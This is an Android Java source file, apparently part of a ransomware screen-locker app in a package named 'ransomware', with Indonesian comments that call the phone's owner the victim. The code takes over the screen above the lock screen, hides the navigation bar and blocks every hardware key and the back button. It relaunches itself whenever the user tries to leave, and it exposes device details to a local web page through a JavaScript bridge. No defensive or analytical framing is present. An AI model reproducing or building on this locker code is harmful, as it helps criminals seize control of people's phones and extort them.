package com.ariel.ransomware;

import android.app.Activity;
import android.os.Build;
import android.os.Bundle;
import android.webkit.JavascriptInterface;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.view.KeyEvent;
import android.view.View;
import android.view.WindowManager;
import android.content.Intent;
import android.os.Handler;

public class MainActivity extends Activity {
    private WebView webView;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD);
        
        // Hide navigation bar & full screen
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
                | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_FULLSCREEN);

        webView = new WebView(this);
        webView.getSettings().setJavaScriptEnabled(true);
        webView.getSettings().setDomStorageEnabled(true);
        webView.setWebViewClient(new WebViewClient());
        
        // Tambahin jembatan buat ngambil data HP korban
        webView.addJavascriptInterface(new DeviceInfo(), "AndroidDevice");
        
        webView.loadUrl("file:///android_asset/index.html");
        setContentView(webView);
    }

    // Class buat nyedot info HP
    public class DeviceInfo {
        @JavascriptInterface
        public String getBrand() { return Build.BRAND; }
        @JavascriptInterface
        public String getModel() { return Build.MODEL; }
        @JavascriptInterface
        public String getAndroidVersion() { return Build.VERSION.RELEASE; }
        @JavascriptInterface public void exitApp() { finishAffinity(); }
    }

    // Block semua tombol fisik
    @Override
    public boolean onKeyDown(int keyCode, KeyEvent event) {
        return true; // Blokir Back, Volume, dll
    }

    @Override
    public void onBackPressed() {
        // Sengaja dikosongin biar ga bisa back
    }

    // Maksa balik ke depan kalau korban kabur
    @Override
    protected void onUserLeaveHint() {
        super.onUserLeaveHint();
        Intent intent = new Intent(this, MainActivity.class);
        intent.addFlags(Intent.FLAG_ACTIVITY_REORDER_TO_FRONT | Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(intent);
    }
}
